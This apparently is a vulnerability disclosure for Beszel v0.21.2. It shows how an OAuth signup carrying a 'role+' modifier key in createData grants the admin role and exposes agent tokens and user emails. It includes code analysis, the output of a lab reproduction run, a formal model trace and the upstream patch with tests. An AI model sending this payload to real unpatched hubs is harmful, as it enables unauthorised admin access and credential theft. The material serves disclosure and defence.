# Beszel v0.21.2 OAuth signup role+ modifier bypasses the admin-role fix

`henrygd/beszel:0.21.2`, released 2026-11-12, forces the literal `role` key to `user` for new OAuth users but leaves PocketBase create-data modifier keys in place. Supplying `createData: {"role+": "admin"}` survives the hook, appends `admin` to the freshly assigned `user` role, and persists `role = "admin"` because the single-select field keeps the last value. The self-registered account can then call the admin-only `GET /api/beszel/config-yaml` endpoint and read system agent fingerprint tokens and user email addresses. The upstream fix, commit `acef4e3da996a5b599c302e1d5686f8b08c874e5` on 2026-12-17, is not in any release tag or official image as of 2026-12-19.

## The bug

At release tag `v0.21.2` (`c97759f0ca4badc824ab0ff43f1571cc3c8f3a72`), `internal/hub/collections.go:31-37` sets the `users` create rule to `@request.context = 'oauth2'` when `USER_CREATION=true`, enabling OAuth self-registration. `internal/hub/hub.go:110` binds `InitializeOAuthUserRole` to the `OnRecordAuthWithOAuth2Request` hook. That hook at `internal/users/users.go:43-51` only overwrites the literal `role` key:

```go
func (um *UserManager) InitializeOAuthUserRole(e *core.RecordAuthWithOAuth2RequestEvent) error {
	if e.IsNewRecord {
		if e.CreateData == nil {
			e.CreateData = make(map[string]any)
		}
		e.CreateData["role"] = oauthDefaultRole(e.App)
	}
	return e.Next()
}
```

Beszel `v0.21.2` pins PocketBase `v0.42.2` (`go.mod:7`). PocketBase accepts the caller-controlled `createData` object at `apis/record_auth_with_oauth2.go:144-154,182`; after the hook returns, `oauth2Submit` clones `e.CreateData` into the create payload at lines 267-279 and sends an internal `POST /api/collections/users/records` through `sendOAuth2RecordCreateRequest` at lines 403-425. The record-create handler resolves modifiers in `apis/record_crud.go:631-638`:

```go
result := record.ReplaceModifiers(info.Body)
```

`Record.ReplaceModifiers` at `core/record_model.go:1374-1403` applies keys shortest first. It therefore applies `role = "user"` before `role+ = "admin"`. `SelectField.FindSetter` and `appendValue` at `core/field_select.go:230-258` append the modifier value to the current field. The `role` field is a single select (`maxSelect: 1`, values `user`, `admin`, `readonly`) defined at `internal/migrations/0_collections_snapshot_0_20_0.go:863-876`. Single-select normalization at `core/field_select.go:156-164` returns the last value, so applying `role` sets `user`, then `role+` appends `admin`, and the resolved `role` field stored on the record is `admin`.

The direct vector `createData: {"role": "admin"}` was fixed in `v0.20.0` for advisory GHSA-wqvf-7262-m7g8 (commit `f7fd3ef403085b64dc8a21a02011105b2251333a`). That fix checks only the literal key, leaving `role+`, `+role`, and `role-` untouched.

The admin middleware at `internal/hub/api.go:39-42` trusts `e.Auth.GetString("role") == "admin"`. `GET /api/beszel/config-yaml` at `internal/hub/api.go:201-202` uses it. The generated YAML at `internal/hub/config/config.go:198-233` includes per-system fingerprint tokens and assigned user emails, and `GetYamlConfig` returns it at lines 280-286.

A fresh official `henrygd/beszel@sha256:b0be90bd4aee2993fde763032a5098ce4386fba43cfe5031ec017b8d9e8c97a2` image (created 2026-11-12T18:35:12.340257492Z, revision `c97759f0ca4badc824ab0ff43f1571cc3c8f3a72`) was started on non-loopback `172.31.2.11:39531` with `USER_CREATION=true` and a mock OIDC provider at `172.31.2.11:39532`. After seeding a regular owner, a system, and agent token `agent-secret-token-1234567890`, the script completed three real authorization-code-plus-PKCE OAuth signups. The direct `{"role":"admin"}` request was reset to `user`, while `{"role+":"admin"}` stored `admin` and received the admin config response:

```console
$ node audit/repro/beszel-oauth-role-modifier-escalation.mjs
Image inspect: sha256:b0be90bd4aee2993fde763032a5098ce4386fba43cfe5031ec017b8d9e8c97a2 ["henrygd/beszel@sha256:b0be90bd4aee2993fde763032a5098ce4386fba43cfe5031ec017b8d9e8c97a2"] 2026-11-12T18:35:12.340257492Z c97759f0ca4badc824ab0ff43f1571cc3c8f3a72
Mock OIDC provider on http://172.31.2.11:39532 (container view http://host.docker.internal:39532)
Hub health: {"message":"API is healthy.","code":200,"data":{}}
Superuser bootstrap login: HTTP=200
Seeded regular owner owner@lab.test (jbeefg7bwnjynb7)
Seeded system ml5yooqlqg1jt5w with agent token agent-secret-token-1234567890
PATCH /api/collections/users oauth2 provider: 200
OAuth2 providers advertised: ["oidc"]
OAuth self-registration tests:
  subject=control  createData={}                       HTTP=200 recorded_role='user' email=control@lab.test
  subject=direct   createData={"role":"admin"}         HTTP=200 recorded_role='user' email=direct@lab.test
  subject=modifier createData={"role+":"admin"}        HTTP=200 recorded_role='admin' email=modifier@lab.test
Stored users (superuser read):
  id=4a4vflfbvtjg1r3 email=bootstrap@lab.test role='admin'
  id=jbeefg7bwnjynb7 email=owner@lab.test role='user'
  id=bly51shfln9my1g email=control@lab.test role='user'
  id=fwfzhua8gsj3wkx email=direct@lab.test role='user'
  id=h7iu2229wh7969m email=modifier@lab.test role='admin'
Admin-only endpoint checks:
  subject=control  GET /api/beszel/config-yaml -> HTTP=403 body='{"data":{},"message":"The authorized record is not allowed to perform this action.","status":403}'
  subject=direct   GET /api/beszel/config-yaml -> HTTP=403 body='{"data":{},"message":"The authorized record is not allowed to perform this action.","status":403}'
  subject=modifier GET /api/beszel/config-yaml -> HTTP=200 body='{"config":"# Values for port, users, and token are optional.\n# Defaults are port 45876, the first created user, and a g'
    config_yaml_contains_agent_token=true contains_owner_email=true
RESULT: role+ modifier created admin; direct role=admin blocked; admin config leaked agent token and owner email
Cleanup: hub container and network removed; ports 39531/39532 closed=true
```

Exact-version OSV queries for `github.com/henrygd/beszel` at `0.21.2` returned `{}`. The package-wide OSV query returned four earlier advisories, all fixed at `0.18.7` or earlier. The GitHub advisory list contains only GHSA-wqvf-7262-m7g8 for OAuth role escalation, with no mention of modifier keys. GitHub's latest release is `v0.21.2`, published 2026-11-12T18:44:44Z. Upstream commit `acef4e3da996a5b599c302e1d5686f8b08c874e5` (`fix(users): always use the default role for new OAuth users`, 2026-12-17) deletes `+role`, `role+`, and `role-` before setting the default role. `git tag --contains acef4e3` is empty. A differential binary built from that commit returned `role='user'` and HTTP 403 for the modifier request.

CVSS 3.1 is **7.1** (`AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N`). Preconditions: `USER_CREATION=true`, an OAuth2/OIDC provider enabled on the `users` collection, and a valid account at that provider; this is privilege escalation from self-registered user to Beszel admin, not an authentication bypass. Confidentiality is high because `config-yaml` exposes agent fingerprint tokens and owner emails. Integrity is low because Beszel admin passes the `requireAdminRole` routes and the role check at `internal/alerts/alerts_api.go:155-158` enables unrestricted `shoutrrr.Send` for `SendTestNotification`, but Beszel admin is distinct from PocketBase superuser and full Hub takeover was not shown. A confidentiality-only score is 6.5; scoring full integrity for all admin capabilities gives 8.1. The original direct-vector advisory was 5.4.

## The model

A self-registered OAuth user must not become an administrator. The invariant: a record created through OAuth self-signup never stores the admin role.

```ts
let oauthSelfSignupEnabled = false;
let signupSubmittedWithRolePlus = false;
let defaultRoleAssigned = false;
let recordSavedWithAdminRole = false;

export function enableOAuthSelfSignup(): void {
  if (oauthSelfSignupEnabled) return;
  oauthSelfSignupEnabled = true;
}

export function submitOAuthSignupWithRolePlus(): void {
  if (!oauthSelfSignupEnabled || signupSubmittedWithRolePlus) return;
  signupSubmittedWithRolePlus = true;
}

export function assignDefaultOAuthRole(): void {
  if (!signupSubmittedWithRolePlus || defaultRoleAssigned) return;
  defaultRoleAssigned = true;
}

export function applyCreateDataModifiers(): void {
  if (!defaultRoleAssigned || recordSavedWithAdminRole) return;
  recordSavedWithAdminRole = true;
}

export function newOAuthUserNeverBecomesAdmin(): boolean {
  return !signupSubmittedWithRolePlus || !recordSavedWithAdminRole;
}
```

## What TLA-ts found

```text
Error: Invariant newOAuthUserNeverBecomesAdmin is violated.

State 1: <Initial predicate>
/\ oauthSelfSignupEnabled = FALSE
/\ signupSubmittedWithRolePlus = FALSE
/\ defaultRoleAssigned = FALSE
/\ recordSavedWithAdminRole = FALSE

State 2: <enableOAuthSelfSignup>
/\ oauthSelfSignupEnabled = TRUE
/\ signupSubmittedWithRolePlus = FALSE
/\ defaultRoleAssigned = FALSE
/\ recordSavedWithAdminRole = FALSE

State 3: <submitOAuthSignupWithRolePlus>
/\ oauthSelfSignupEnabled = TRUE
/\ signupSubmittedWithRolePlus = TRUE
/\ defaultRoleAssigned = FALSE
/\ recordSavedWithAdminRole = FALSE

State 4: <assignDefaultOAuthRole>
/\ oauthSelfSignupEnabled = TRUE
/\ signupSubmittedWithRolePlus = TRUE
/\ defaultRoleAssigned = TRUE
/\ recordSavedWithAdminRole = FALSE

State 5: <applyCreateDataModifiers>
/\ oauthSelfSignupEnabled = TRUE
/\ signupSubmittedWithRolePlus = TRUE
/\ defaultRoleAssigned = TRUE
/\ recordSavedWithAdminRole = TRUE
```

## The fix

Upstream deletes PocketBase's role modifier keys before assigning the default role, so `role+` cannot append `admin` on top of the forced `user` value:

```diff
diff --git a/internal/users/oauth_test.go b/internal/users/oauth_test.go
index f929180..9b387de 100644
--- a/internal/users/oauth_test.go
+++ b/internal/users/oauth_test.go
@@ -45,6 +45,12 @@ func TestOAuthUserRole(t *testing.T) {
 		// admin and unknown values must never be granted through self-registration
 		{`{}`, "admin", "user"},
 		{`{"role":"readonly"}`, "bogus", "user"},
+		// role modifiers are ignored
+		{`{"role+":"admin"}`, "", "user"},
+		{`{"role+":["admin"]}`, "readonly", "readonly"},
+		{`{"role":"admin","role+":"admin"}`, "", "user"},
+		{`{"+role":"admin"}`, "", "user"},
+		{`{"role-":"readonly"}`, "readonly", "readonly"},
 	} {
 		t.Run(tc.createData+"/default="+tc.defaultRole, func(t *testing.T) {
 			t.Setenv("OAUTH_DEFAULT_USER_ROLE", tc.defaultRole)
diff --git a/internal/users/users.go b/internal/users/users.go
index 4c88831..011ef96 100644
--- a/internal/users/users.go
+++ b/internal/users/users.go
@@ -45,6 +45,10 @@ func (um *UserManager) InitializeOAuthUserRole(e *core.RecordAuthWithOAuth2Reque
 		if e.CreateData == nil {
 			e.CreateData = make(map[string]any)
 		}
+		// Drop role modifiers so the default is always used.
+		for _, key := range []string{"+role", "role+", "role-"} {
+			delete(e.CreateData, key)
+		}
 		e.CreateData["role"] = oauthDefaultRole(e.App)
 	}
 	return e.Next()
```
